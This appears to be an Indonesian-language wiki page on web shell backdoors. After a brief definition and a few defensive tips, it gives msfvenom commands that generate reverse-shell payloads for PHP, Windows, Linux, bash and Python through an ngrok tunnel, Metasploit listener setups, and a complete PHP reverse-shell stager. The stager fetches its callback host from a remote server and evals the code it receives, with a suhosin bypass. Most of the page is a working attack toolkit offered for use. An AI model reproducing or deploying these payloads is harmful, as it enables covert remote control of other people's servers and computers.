## [?] Pembahasan Web Shell Backdoor
Selamat Datang Di wiki By Indo Security! Lihat Dokumentasi Di Bawah ini Mengenai Penjelasan Detail 
Tentang Web Shell Backdoor Dan Cara Menggunakan Nya Dan Berbagai Informasi Lain Nya

**Backdoor adalah perangkat lunak yang digunakan untuk mengakses sistem, aplikasi, atau jaringan tanpa harus menangani proses autentikasi**
**Backdoor disisipkan ke dalam kode sistem maupun sebuah program secara diam-diam sehingga pengguna tidak mengetahui ada backdoor pada sistemnya**

***

## [?] Seberapa Bahaya Nya Backdoor
Dengan memasang backdoor pada server, seorang hacker bisa Memasukan malware ke pengunjung website. Malware yang biasa Dimasukkan adalah Ransomware atau Adware Dimana Hacker bisa Mendapat keuntungan. Kalau website Anda terkena serangan ini, website Anda akan diblock langsung oleh browser seperti Chrome dan Opera.
* Hati-hati dengan email yang Anda terima hacker bisa saja Mengirim Virus Untuk Mendapatkan Hak Akses Leptop Anda
* Gunakan software anti-virus. Pastikan bahwa anti-virus Anda sudah terupdate ke versi terbaru Saat Ini 
* Hati-hati dengan software open-source pastikan bahwa software yang Anda gunakan mendapat rating bagus Dan Aman 

***
## [x] Shell Backdoor For Metasploit
* Backdoor Di Metasploit Mengacu Pada Modul Exploit. Ada Tiga Jenis Modul Payload Dalam Metasploit Framework: Singles, Stagers, dan Stages. Jenis-jenis yang berbeda ini memungkinkan untuk banyak fleksibilitas dan dapat berguna di berbagai jenis skenario

* Membuat Shell Backdoor Menggunakan AntarMuka Garis Printah Msfvenom MSFvenom adalah kombinasi dari Msfpayload dan Msfencode, menempatkan kedua alat ini ke dalam instance Framework tunggal. msfvenom menggantikan msfpayload dan msfencode pada 8 Juni 2015.

***
### [>] Shell Backdoor Metasploit For Ngrok
Ngrok adalah proxy server untuk membuat / membuka jaringan private melalui NAT atau firewall untuk menghubungkan localhost ke internet dengan tunnel yang aman.
Jika Sudah Seperti Dibawah Kita Bisa Memasukan IP publick Untuk Web Shell Nya

```
ngrok by @Byindosecurity

Session Status                online                                                                           
Account                       @gmail.com (Plan: Free)                                 
Version                       6.2.1                                                                 
Region                        United States (us)                                         
Web Interface                 http://127.2.2.1:0391                                                                           
Forwarding                    tcp://tcp.ngrok.io:15128 -> localhost:22                           
                                                                                            
Connections                   ttl     opn     rt1     rt5     p50     p90                   
                              0        0       0.0     0.00     00.0    0.00 

```
***
### [>] Shell Backdoor Metasploit For Website
```
create Web Shell
* msfvenom -p php/meterpreter/reverse_tcp LHOST=0.tcp.ngrok.io LPORT=[PORT] -f raw > Webshell.php

Use Web Shell
* use exploit/multi/handler
* set payload php/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [>] Shell Backdoor Metasploit For Windows
```
create Web Shell
* msfvenom -p windows/meterpreter/reverse_tcp LHOST=0.tcp.ngrok.io LPORT=[PORT] -f exe > Webshell.exe

Use Web Shell
* use exploit/multi/handler
* set payload windows/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [>] Shell Backdoor Metasploit For Linux
```
create Web Shell
* msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=0.tcp.ngrok.io LPORT=[PORT] -f elf > Webshell.elf

Use Web Shell
* use exploit/multi/handler
* set payload linux/x86/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [>] Shell Backdoor Metasploit For Bash
```
create Web Shell
* msfvenom -p  cmd/unix/reverse_bash LHOST=0.tcp.ngrok.io LPORT=[PORT] -f raw > shell.sh

Use Web Shell
* use exploit/multi/handler
* set payload cmd/unix/reverse_bash
* set lhost 127.0.0.1
* set lport 22
* exploit
```
### [>] Shell Backdoor Metasploit For Python
```
create Web Shell
* msfvenom -p python/meterpreter/reverse_tcp lhost=0.tcp.ngrok.io lport=15527 -f raw -o Webshell.py

Use Web Shell
* use exploit/multi/handler
* set payload python/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [<] Cara Remote IP Dan Port Shell Backdoor PHP
> * $ip = file_get_contents ("Web-Server"); && $port = file_get_contents ("Web-Server");

Dan Diweb-Server Nya Silahkan Kalian Bikin File Seperti Ini :

> * host.txt (e.g "0.tcp.ngrok.io") && port.txt (e.g "13337")

### [<] Berikut Contoh Source Code Shell PHP :
***
```
Generate Shell Metasploit

/*<?php /**/ error_reporting(0); 
	$ip = file_get_contents("https://<yourdomain>/host.txt"); 
	$port = file_get_contents("https://<yourdomain>/port.txt"); 
	if (($f = 'stream_socket_client') && is_callable($f)) { 
		$s = $f("tcp://{$ip}:{$port}"); $s_type = 'stream'; 
	} if (!$s && ($f = 'fsockopen') && is_callable($f)) { 
		$s = $f($ip, $port); $s_type = 'stream'; 
	} if (!$s && ($f = 'socket_create') && is_callable($f)) { 
		$s = $f(AF_INET, SOCK_STREAM, SOL_TCP); $res = @socket_connect($s, $ip, $port); if (!$res) { 
			die(); } $s_type = 'socket'; 
		} if (!$s_type) { die('no socket funcs'); 
	} if (!$s) { 
		die('no socket'); 
	} switch ($s_type) { 
		case 'stream': $len = fread($s, 4); break; case 'socket': $len = socket_read($s, 4); break; 
	} if (!$len) { 
		die(); 
	} $a = unpack("Nlen", $len); $len = $a['len']; $b = ''; while (strlen($b) < $len) { 
		switch ($s_type) { 
			case 'stream': $b .= fread($s, $len-strlen($b)); break; case 'socket': $b .= socket_read($s, $len-strlen($b)); break; 
		} } $GLOBALS['msgsock'] = $s; $GLOBALS['msgsock_type'] = $s_type; if (extension_loaded('suhosin') && ini_get('suhosin.executor.disable_eval')) { 
			$suhosin_bypass=create_function('', $b); $suhosin_bypass(); 
		} else { 
			eval($b); 
		} die();
```
***
## [x] Generate Shell Metasploit
```
Metasploit Listeners

1.   android/meterpreter/reverse_tcp
2.   cmd/windows/reverse_powershell
3.   java/jsp_shell_reverse_tcp
4.   linux/x64/meterpreter_reverse_https
5.   linux/x64/meterpreter_reverse_tcp
6.   linux/x64/shell/reverse_tcp
7.   osx/x64/meterpreter_reverse_https
8.   osx/x64/meterpreter_reverse_tcp
9.   php/meterpreter/reverse_tcp
10.  python/meterpreter_reverse_https
11.  python/meterpreter_reverse_tcp
12.  windows/x64/meterpreter_reverse_https
13.  windows/x64/meterpreter_reverse_tcp
14.  Previous menu
```








